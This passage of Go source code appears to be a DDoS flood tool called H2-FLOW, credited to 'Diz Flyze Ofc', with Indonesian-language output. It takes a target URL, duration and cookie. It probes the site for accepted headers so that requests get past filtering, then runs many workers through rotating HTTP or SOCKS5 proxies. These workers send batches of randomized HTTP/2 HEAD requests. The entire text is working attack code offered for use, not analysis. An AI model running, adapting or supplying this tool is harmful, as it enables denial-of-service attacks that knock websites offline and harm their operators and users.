			cookies = append(cookies, name+"="+strconv.FormatInt(rng.Int63(), 16))
		}
	}
	if len(cookies) > 0 {
		h = append(h, headerItem{"cookie", strings.Join(cookies, "; ")})
	}

	pseudoCount := 4
	if len(h) > pseudoCount {
		rng.Shuffle(len(h)-pseudoCount, func(i, j int) {
			h[pseudoCount+i], h[pseudoCount+j] = h[pseudoCount+j], h[pseudoCount+i]
		})
	}

	return h
}

func attackWorker(ctx context.Context, host, path, cookie string, cfg probeConfig, wg *sync.WaitGroup) {
	defer wg.Done()
	rng := rand.New(rand.NewSource(time.Now().UnixNano() + rand.Int63()))

	for ctx.Err() == nil {
		conn, err := openH2Conn(ctx, host, pickProxy(rng))
		if err != nil {
			select {
			case <-ctx.Done():
				return
			case <-time.After(500 * time.Millisecond):
			}
			continue
		}

		disarm := closeOnCancel(ctx, conn.tlsConn)

		drainCtx, drainCancel := context.WithCancel(ctx)
		go conn.drain(drainCtx)

		for ctx.Err() == nil && !conn.isClosed() {
			batch := make([][]byte, BatchSize)
			for i := range batch {
				var pbuf bytes.Buffer
				h := generateRequest(rng, host, path, cookie, cfg)
				conn.encoder.EncodeHeaders(h, &pbuf)
				batch[i] = append([]byte(nil), pbuf.Bytes()...)
			}
			if err := conn.sendBatch(batch); err != nil {
				break
			}
		}

		disarm()
		drainCancel()
		conn.close()
	}
}

func runAttack(tgt string, dur int, cookie string) {
	parsed, err := url.Parse(tgt)
	if err != nil {
		fmt.Println("invalid target")
		return
	}
	host := parsed.Hostname()
	if strings.HasPrefix(host, "www.") {
		host = host[4:]
	}
	path := parsed.Path
	if path == "" {
		path = "/"
	}

	fmt.Println("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")

	cfg := probeConfig{}
	var wg sync.WaitGroup
	wg.Add(9)
	var (
		probeDone int
		probeMu   sync.Mutex
	)
	probe := func(name string, fn func()) {
		defer wg.Done()
		fn()
		probeMu.Lock()
		probeDone++
		d := probeDone
		probeMu.Unlock()
		fmt.Printf("[ Bypassed ] ▶ [ %-10s ] ▶ [ %d%% ]\n", name, (d*100)/9)
	}
	go probe("PMP", func() { cfg.MaxPath = PMP(host, path, randomProxy()) })
	go probe("PMH", func() { cfg.MaxHeader = PMH(host, path, randomProxy()) })
	go probe("PHR", func() { cfg.Supported = PHR(host, path, randomProxy()) })
	go probe("HSP", func() { cfg.HTTPVersion = HSUPPORT(host, randomProxy()) })
	go probe("ORIGIN", func() { cfg.ValidOrigins = ORIGIN(host, path, randomProxy()) })
	go probe("UA", func() { cfg.ValidUAs = UA_TEST(host, path, randomProxy()) })
	go probe("REFFERER", func() { cfg.ValidReferers = REFFERER(host, path, randomProxy()) })
	go probe("ENCOD", func() { cfg.ValidEncodings = ENCOD(host, path, randomProxy()) })
	go probe("CACHE", func() { cfg.ValidCache = CACH(host, path, randomProxy()) })
	wg.Wait()

	fmt.Println("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n")

	fmt.Printf("%s", MASA_DEPAN_NYA)
	fmt.Println("\n:::::::-.  :::::::::      .,~:::::    .:::.")
	fmt.Printf("%s", PUNYA_LU_PUCAT)
	fmt.Println(" ;;,   `';,'`````;;;    ,;;;'````'   ,;'``;.")
	fmt.Printf("%s", PUNYAMU)
	fmt.Println(" `[[     [[    .n[['    [[[          ''  ,['")
	fmt.Printf("%s", PUCAT)
	fmt.Println("  $$,    $$  ,$$P\" cccc $$$          .c$$P'")
	fmt.Printf("%s", MERAH)
	fmt.Println("  888_,o8P',888bo,_     `88bo,__,o, d88 _,oo,")
	fmt.Printf("%s", CANDY)
	fmt.Println("  MMMMP\"`   `\"\"*UMM       \"YUMMMMMP\"MMMUP*\"^^")
	fmt.Printf("%s", HAPUS)
	fmt.Printf("%s━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━%s\n", MERAH, HAPUS)

	printInfo := func(label, value, status string) {
		if status != "" {
			fmt.Printf("%s〇%s %s%s%s %s:%s %s%s%s %s[%s%s%s]\n",
				IJO, HAPUS, PUTIH, label, HAPUS, MERAH, HAPUS,
				PUTIH, value, HAPUS, MERAH, IJO, status, MERAH)
		} else {
			fmt.Printf("%s〇%s %s%s%s %s:%s %s%s%s\n",
				IJO, HAPUS, PUTIH, label, HAPUS, MERAH, HAPUS, PUTIH, value, HAPUS)
		}
	}
	printInfo("Author", "Diz Flyze Ofc              ", "True")
	printInfo("Target", host, "")
	printInfo("Port  ", "443                        ", "True")
	printInfo("Method", "HEAD   ", "True")
	printInfo("Mode  ", "Blast Web              ", "True")
	printInfo("Worker", fmt.Sprintf("%d                       ", Workers), "True")
	printInfo("Batch ", fmt.Sprintf("%d                       ", BatchSize), "True")
	if len(proxyPool) > 0 {
		printInfo("Proxy ", fmt.Sprintf("%-27d", len(proxyPool)), "True")
		printInfo("P-Type", fmt.Sprintf("%-27s", defaultProxyScheme), "True")
	} else {
		printInfo("Proxy ", "DIRECT      ", "")
	}
	printInfo("HTTP  ", fmt.Sprintf("%-24s   ", cfg.HTTPVersion), "True")
	if cookie != "" {
		fmt.Printf("%s〇%s %sCookie%s %s:%s %s                            [%s%s%s]\n",
			IJO, HAPUS, PUTIH, HAPUS, MERAH, HAPUS, MERAH, IJO, "True", MERAH)
	} else {
		fmt.Printf("%s〇%s %sCookie%s %s:%s %s                            [%s%s%s]\n",
			IJO, HAPUS, PUTIH, HAPUS, MERAH, HAPUS, PUTIH, IJO, "None", PUTIH)
	}
	fmt.Printf("%s━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━%s\n", MERAH, HAPUS)

	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(dur)*time.Second)
	defer cancel()

	start := time.Now()
	go func() {
		ticker := time.NewTicker(time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-ticker.C:
				el := int(time.Since(start).Seconds())
				fmt.Printf("\r%s〇%s %sTime  %s %s:%s %s%02d/%ds%s                    %s[%s%s%s]\033[K",
					IJO, HAPUS, PUTIH, HAPUS, MERAH, HAPUS,
					PUTIH, el, dur, HAPUS, MERAH, IJO, "True", MERAH)
			}
		}
	}()

	var wg2 sync.WaitGroup
	for i := 0; i < Workers; i++ {
		wg2.Add(1)
		go attackWorker(ctx, host, path, cookie, cfg, &wg2)
	}

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, syscall.SIGINT, syscall.SIGTERM)
	doneCh := make(chan struct{})
	go func() {
		wg2.Wait()
		close(doneCh)
	}()
	select {
	case <-sig:
		cancel()
		<-doneCh
	case <-doneCh:
	}
	fmt.Println()
}

func main() {
	proxyFlag := flag.String("proxy", "http", "proxy type: http or socks5")
	flag.Parse()

	s := strings.ToLower(*proxyFlag)
	if s == "socks5" || s == "socks5h" {
		defaultProxyScheme = s
	} else {
		defaultProxyScheme = "http"
	}

	loadProxies()

	args := flag.Args()
	if len(args) < 1 {
		fmt.Println("Cara pakai: H2-FLOW.go [-proxy http|socks5] <target> <duration> <cookie>")
		os.Exit(1)
	}

	tgt := args[0]
	dur := 0
	if len(args) >= 2 {
		if d, err := strconv.Atoi(args[1]); err == nil && d > 0 {
			if d > 120 {
				fmt.Println("Durasi maksimal 120s")
				dur = 120
			} else {
				dur = d
			}
		}
	}
	cookie := ""
	if len(args) >= 3 {
		cookie = args[2]
	}
	if dur == 0 {
		dur = 120
	}
	runAttack(tgt, dur, cookie)
}
